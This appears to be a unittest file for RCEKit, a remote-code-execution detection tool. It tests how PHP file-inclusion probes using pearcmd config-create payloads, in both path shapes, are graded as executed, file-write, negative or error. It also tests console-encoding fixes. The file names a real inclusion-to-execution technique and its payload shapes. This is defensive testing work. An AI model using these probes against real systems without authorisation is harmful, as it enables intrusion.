        # The property the distinct names exist for, stated as behaviour rather
        # than as a count: hand one probe the file a different probe wrote and
        # it must not read that as its own execution.
        first, later = self._exec_probes()[:2]
        self.assertNotEqual(first.carrier, later.carrier)
        verdict = self._method().confirm(
            self._observe(f"<html>{first.expected}</html>",
                          body="Warning: include(): Failed opening"), later)
        self.assertNotEqual(verdict.status, rcekit.EXECUTION_TIER,
                            "a probe confirmed on a file another probe wrote")
        self.assertEqual(verdict.status, "negative")

    def test_both_pearcmd_path_shapes_are_sent_because_the_sink_decides(self):
        """Whether the traversal names `pearcmd.php` or `pearcmd` is a property
        of the sink, not of the target, so both go out and at most one confirms.

        A bare ``include $_GET['file'];`` opens exactly the path it is given and
        PHP appends nothing, so the extension has to be in the payload. A
        framework loader that builds its own filename appends `.php` itself --
        ThinkPHP's language loader includes ``$file . '.php'`` -- so the path it
        is handed must not carry one. Both were measured: php/inclusion reaches
        `executed` on the suffixed shape and `negative` on the other, and
        thinkphp/lang-rce does the reverse. With one shape only, RCEKit reported
        a clean `negative` on a sink it reaches."""
        payloads = {p.carrier.split("/")[0]: p.payload for p in self._exec_probes()}
        self.assertIn("php_pearcmd_config_create", payloads)
        self.assertIn("php_pearcmd_config_create_with_extension", payloads)
        bare = payloads["php_pearcmd_config_create"]
        suffixed = payloads["php_pearcmd_config_create_with_extension"]
        self.assertIn("php/pearcmd&", bare,
                      "the shape for a sink that appends its own extension")
        self.assertIn("php/pearcmd.php&", suffixed,
                      "the shape for a sink that opens the path as given")
        # Neither is the other with a suffix bolted on: the traversal is the
        # only difference, and the written file is `.php` in both.
        self.assertEqual(bare.replace("php/pearcmd&", "php/pearcmd.php&").split("&/")[0],
                         suffixed.split("&/")[0])

    # -- the ladder ------------------------------------------------------------

    def test_the_product_in_the_fetched_file_is_execution(self):
        probe = self._exec_probes()[0]
        verdict = self._method().confirm(self._observe(f"x {probe.expected} y"), probe)
        self.assertEqual(verdict.status, rcekit.EXECUTION_TIER)
        self.assertIn("EXECUTED", verdict.evidence)

    def test_the_source_served_verbatim_is_a_file_write_not_execution(self):
        # The near neighbour, and the distinction `write` has drawn since
        # 2.31.0: the file is on the target and nothing interpreted it.
        probe = self._exec_probes()[0]
        verdict = self._method().confirm(self._observe(f"cfg {probe.forbidden} end"), probe)
        self.assertEqual(verdict.status, "file-write")
        self.assertIn("not RCE", verdict.evidence)

    def test_a_product_in_the_control_too_is_inconclusive(self):
        probe = self._exec_probes()[0]
        verdict = self._method().confirm(
            self._observe(probe.expected, control=probe.expected), probe)
        self.assertEqual(verdict.status, "inconclusive")

    def test_neither_product_nor_source_is_negative(self):
        probe = self._exec_probes()[0]
        self.assertEqual(
            self._method().confirm(self._observe("#PEAR_Config 0.9"), probe).status,
            "negative")

    def test_an_unfetchable_file_is_an_error_not_a_negative(self):
        # The write answered and the read-back did not, so the run learned
        # nothing about whether anything was interpreted.
        probe = self._exec_probes()[0]
        verdict = self._method().confirm(self._observe(None), probe)
        self.assertEqual(verdict.status, "error")

    def test_a_delivery_failure_is_still_an_error(self):
        probe = self._exec_probes()[0]
        verdict = self._method().confirm(
            Observation(status=None, body="refused", control_body=""), probe)
        self.assertEqual(verdict.status, "error")

    # -- the gate the project mandates, for this rung --------------------------

    def test_the_rung_confirms_only_where_the_written_file_is_interpreted(self):
        """Three targets, three verdicts. One writes and interprets; one writes
        and serves the file verbatim; one writes nothing. A rung that confirmed
        on the second would be calling an uninterpreted file execution, which is
        the whole distinction this ladder exists for."""
        import re as _re
        written = {}

        def make_route(mode):
            def route(method, path, params, headers, body):
                query = headers.get("X-Rcekit-Query", "")
                match = _re.search(r"/(<\?=(\d+)\*(\d+)\?>)\+(rk[a-z]+)\.php", query)
                if match:
                    name = match.group(4) + ".php"
                    if mode == "interpret":
                        written[name] = str(int(match.group(2)) * int(match.group(3)))
                    elif mode == "verbatim":
                        written[name] = match.group(1)
                    return 200, "wrote"
                leaf = path.lstrip("/")
                return 200, written.get(leaf, "not found")
            return route

        for mode, expected in (("interpret", rcekit.EXECUTION_TIER),
                               ("verbatim", "file-write"),
                               ("nothing", "negative")):
            written.clear()
            with local_target(make_route(mode)) as base:
                probe = [p for p in rcekit.FileInclude(
                    self.gen,
                    {"probe_depth": "quick", "max_safety": "stateful",
                     "include_write_url": base + "/{name}"}
                ).build_probes(self.rec, random.Random(5)) if p.followup][0]
                method = rcekit.FileInclude(
                    self.gen, {"probe_depth": "quick", "max_safety": "stateful",
                               "include_write_url": base + "/{name}"})
                # The fixture reads the query off a header, so the payload is
                # handed over directly rather than through the URL encoder --
                # the encoding path has its own tests.
                import urllib.request
                req = urllib.request.Request(
                    probe.followup["url"] if mode == "nothing" else base + "/write",
                    headers={"X-Rcekit-Query": probe.payload})
                try:
                    urllib.request.urlopen(req, timeout=5).read()
                except Exception:
                    pass
                fetched = None
                try:
                    fetched = urllib.request.urlopen(
                        probe.followup["url"], timeout=5).read().decode()
                except Exception:
                    pass
                verdict = method.confirm(
                    Observation(status=200, body="wrote", control_body="",
                                followup_body=fetched,
                                channels=[("response body", "wrote")],
                                control_channels=[("response body", "")]), probe)
            self.assertEqual(verdict.status, expected, f"mode={mode}")


class ConsoleOutputEncodingTestCase(unittest.TestCase):
    """What RCEKit prints has to survive the console it is printed to.

    Python encodes stdout with the locale's codec. On Windows that is normally
    cp1252, which has no byte for most of the punctuation a document would use,
    and a `print` of such a character raises `UnicodeEncodeError` -- an
    exception that unwinds out of `main` and replaces the rest of the report
    with a traceback carrying the module's absolute path. Found at 3.12.0,
    where three strings carried U+2192: the two non-execution section closings
    and `time`'s own evidence summary. CI runs on Linux under UTF-8 and had
    never seen it, so these tests pin the codec rather than trusting the
    machine they run on."""

    # Written out rather than derived, because the point is that each one is a
    # deliberate exception somebody justified. A byte-order mark is input the
    # tool has to RECOGNISE, in `strip_bom`; it is never emitted.
    ALLOWED = {"﻿": "_BOM, matched in request bodies and never printed"}

    def _docstring_ids(self, tree):
        ids = set()
        for node in ast.walk(tree):
            if not isinstance(node, (ast.Module, ast.ClassDef, ast.FunctionDef,
                                     ast.AsyncFunctionDef)):
                continue
            first = node.body[0] if node.body else None
            if (isinstance(first, ast.Expr)
                    and isinstance(first.value, ast.Constant)
                    and isinstance(first.value.value, str)):
                ids.add(id(first.value))
        return ids

    def _offenders(self):
        """Every string literal outside a docstring carrying a character cp1252
        cannot encode, as (line, codepoint).

        Docstrings are excluded because nothing reads `__doc__`: the module has
        no `--help` path through it and no listing prints one, which was checked
        rather than assumed. A comment is not a string literal, so prose in one
        is out of scope for the same reason."""
        source = SCRIPT.read_text(encoding="utf-8")
        tree = ast.parse(source)
        docstrings = self._docstring_ids(tree)
        bad = []
        for node in ast.walk(tree):
            if (not isinstance(node, ast.Constant)
                    or not isinstance(node.value, str)
                    or id(node) in docstrings):
                continue
            for char in node.value:
                if char in self.ALLOWED:
                    continue
                try:
                    char.encode("cp1252")
                except UnicodeEncodeError:
                    bad.append((node.lineno, "U+%04X" % ord(char)))
        return sorted(set(bad))

    def test_nothing_rcekit_can_print_needs_more_than_cp1252(self):
        offenders = self._offenders()
        self.assertEqual(
            offenders, [],
            "rcekit.py carries string literals a cp1252 console cannot encode, "
            f"at {offenders}. Printing one kills the run mid-report with a "
            "traceback. Use the ASCII spelling -- `->` for an arrow -- or, if "
            "the character is input the tool has to recognise rather than text "
            "it emits, add it to ALLOWED with the reason.")

    def test_every_allowed_exception_is_still_in_the_file(self):
        """An exception list nobody prunes stops being a list of decisions and
        becomes a hole, so each entry has to still be earning its place.

        Read from the parsed literals rather than from the source text, because
        the source spells this one as the escape `\ufeff` and a search of the
        characters would never find it -- which is how this test failed first."""
        tree = ast.parse(SCRIPT.read_text(encoding="utf-8"))
        literals = "".join(node.value for node in ast.walk(tree)
                           if isinstance(node, ast.Constant)
                           and isinstance(node.value, str))
        for char, why in self.ALLOWED.items():
            self.assertIn(char, literals,
                          f"ALLOWED still excuses U+{ord(char):04X} ({why}), "
                          "which is no longer in rcekit.py -- drop the entry")

    def test_the_report_finishes_on_a_cp1252_console(self):
        """The end-to-end shape of the original failure, with the codec forced
        so this holds on CI too.

        The legacy chain path prints a `needs-review` section, closes it, and
        then names its own ceiling. Before the fix the process died at the
        closing line: the findings had been printed, the two lines after them
        had not, and the exit status was 1 from an unhandled exception."""
        with chain_target(True) as (base, _counter),                 tempfile.TemporaryDirectory() as tmp:
            profile = Path(tmp) / "chain.json"
            profile.write_text(json.dumps(chain_profile(base)), encoding="utf-8")
            result = subprocess.run(
                [sys.executable, str(SCRIPT), "--acknowledge-consent",
                 "--verify-chain", str(profile), "--categories", "basic_enum",
                 "--environments", "unix", "--contexts", "raw",
                 "--max-payloads", "2"],
                cwd=str(REPO_ROOT), capture_output=True, timeout=120,
                # Decoded with the codec the child was TOLD to use, not the
                # parent's. `text=True` would use the parent's locale, which on
                # this machine happens to be cp1252 too -- so the mismatch was
                # invisible here and broke CI, where the locale is UTF-8 and the
                # report's em dash arrives as the single byte 0x97.
                encoding="cp1252",
                env=dict(os.environ, PYTHONIOENCODING="cp1252"))
        self.assertEqual(result.returncode, 0, result.stderr[-600:])
        self.assertNotIn("UnicodeEncodeError", result.stderr)
        self.assertIn("NEEDS-REVIEW", result.stdout, "the findings still print")
        self.assertIn("reaches needs-review at best", result.stdout,
                      "and the report runs to its end rather than stopping at "
                      "the first character cp1252 cannot carry")

    def test_an_unencodable_character_degrades_instead_of_raising(self):
        """The second half of the fix, and the reason it is there: the guard
        above holds only while someone remembers it.

        `soften_console_encoding` sets `errors="replace"` on the real streams,
        so a character that slips past the guard prints as `?` and the report
        finishes. A report one character wrong is worth having; a traceback in
        place of a report is not."""
        import io
        buffer = io.TextIOWrapper(io.BytesIO(), encoding="cp1252", newline="")
        self.assertEqual(buffer.errors, "strict")
        with self.assertRaises(UnicodeEncodeError):
            buffer.write(chr(0x2192))
            buffer.flush()
        stdout, stderr = sys.stdout, sys.stderr
        fresh = io.TextIOWrapper(io.BytesIO(), encoding="cp1252", newline="")
        try:
            sys.stdout = sys.stderr = fresh
            rcekit.soften_console_encoding()
            self.assertEqual(fresh.errors, "replace")
            fresh.write("a" + chr(0x2192) + "b")
            fresh.flush()
        finally:
            sys.stdout, sys.stderr = stdout, stderr
        self.assertEqual(fresh.buffer.getvalue(), b"a?b")

    def test_a_real_run_hardens_its_own_streams(self):
        """`main` has to install it, which calling the helper directly does not
        show -- and the first version of these tests did not check: removing the
        call from `main` left every one of them passing, because the three
        strings are ASCII now and nothing unencodable is printed either way.

        So this asks the process itself, after a full run, what its stdout does
        with a character the codec has no byte for. Written as one line of
        semicolon-separated statements rather than a multi-line program, so the
        probe carries no escape sequence of its own."""
        probe = ("import rcekit, sys; rcekit.main(['--doctor']); "
                 "sys.stderr.write('ERRORS=' + str(sys.stdout.errors))")
        result = subprocess.run(
            [sys.executable, "-c", probe],
            cwd=str(REPO_ROOT), capture_output=True, timeout=120,
            # `--doctor` prints pure ASCII, measured, so both codecs read it
            # alike. Paired anyway: forcing the child's codec and decoding with
            # the parent's is the mistake, not the byte that happens to expose
            # it, and the next line of output added here would expose it.
            encoding="cp1252",
            env=dict(os.environ, PYTHONIOENCODING="cp1252"))
        self.assertIn("ERRORS=replace", result.stderr,
                      "a completed run left stdout strict, so the next "
                      f"unencodable character kills it: {result.stderr[-300:]}")

    def test_a_replaced_stream_is_left_alone(self):
        # A host application or a test harness that put its own object on
        # sys.stdout owns it. Reaching into something with no `reconfigure` --
        # or raising because it has none -- would be the library overstepping.
        import io
        stdout, stderr = sys.stdout, sys.stderr
        try:
            sys.stdout = sys.stderr = io.StringIO()
            rcekit.soften_console_encoding()      # must not raise
        finally:
            sys.stdout, sys.stderr = stdout, stderr


class ForcedCodecPairingTestCase(unittest.TestCase):
    """A test that forces a child's output codec has to decode with it.

    `subprocess.run(..., text=True)` decodes the captured bytes with the
    **parent's** locale. Handing the child `PYTHONIOENCODING=cp1252` and
    reading it back with `text=True` therefore works only where the parent's
    locale happens to be cp1252 as well -- which on the Windows machine these
    tests were written on it is, so the mismatch was invisible here and broke
    CI, where the locale is UTF-8 and the report's em dash arrives as the
    single byte 0x97 that UTF-8 cannot start a character with.

    That is the mirror image of the bug the tests it was written for exist to
    catch: one half of the asymmetry hides on Linux, the other on Windows, and
    the local environment obligingly hid whichever half was being introduced.
    So the pairing is checked here rather than remembered -- there are two call
    sites today and the next one will be written by somebody who has not read
    this docstring."""

    TEST_FILES = sorted(Path(__file__).resolve().parent.glob("test_*.py"))

    @staticmethod
    def _forced_codec(call):
        """The codec a call forces on its child through the environment, or
        ``None``.

        Read from anywhere inside the `env` argument, because the idiom is
        `env=dict(os.environ, PYTHONIOENCODING="cp1252")` and the name sits in a
        nested call rather than at the top level."""
        for keyword in call.keywords:
            if keyword.arg != "env":
                continue
            for node in ast.walk(keyword.value):
                if (isinstance(node, ast.keyword)
                        and node.arg == "PYTHONIOENCODING"
                        and isinstance(node.value, ast.Constant)
                        and isinstance(node.value.value, str)):
                    return node.value.value
        return None

    def _offenders(self):
        """Every call that forces a codec on its child and does not decode with
        the same one, as (file, line, forced, declared)."""
        bad = []
        for path in self.TEST_FILES:
            tree = ast.parse(path.read_text(encoding="utf-8"))
            for node in ast.walk(tree):
                if not isinstance(node, ast.Call):
                    continue
                forced = self._forced_codec(node)
                if forced is None:
                    continue
                declared = None
                for keyword in node.keywords:
                    if (keyword.arg == "encoding"
                            and isinstance(keyword.value, ast.Constant)):
                        declared = keyword.value.value
                if declared != forced:
                    bad.append((path.name, node.lineno, forced, declared))
        return sorted(bad)

    def test_a_call_that_forces_a_codec_decodes_with_it(self):
        offenders = self._offenders()
        self.assertEqual(
            offenders, [],
            "these calls hand a child PYTHONIOENCODING and then decode its "
            f"output with something else: {offenders}. Pass the same codec as "
            "`encoding=` instead of `text=True`, which uses the parent's "
            "locale and so passes or fails depending on the machine.")

    def test_the_check_has_something_to_look_at(self):
        # Vacuous the moment the idiom is spelled differently, and a check that
        # passes by finding nothing is the failure mode this class is about.
        found = [(path.name, node.lineno)
                 for path in self.TEST_FILES
                 for node in ast.walk(ast.parse(path.read_text(encoding="utf-8")))
                 if isinstance(node, ast.Call)
                 and self._forced_codec(node) is not None]
        self.assertTrue(
            found,
            "no test forces a child's output codec any more -- if that is "
            "deliberate, remove this class with the tests that did")
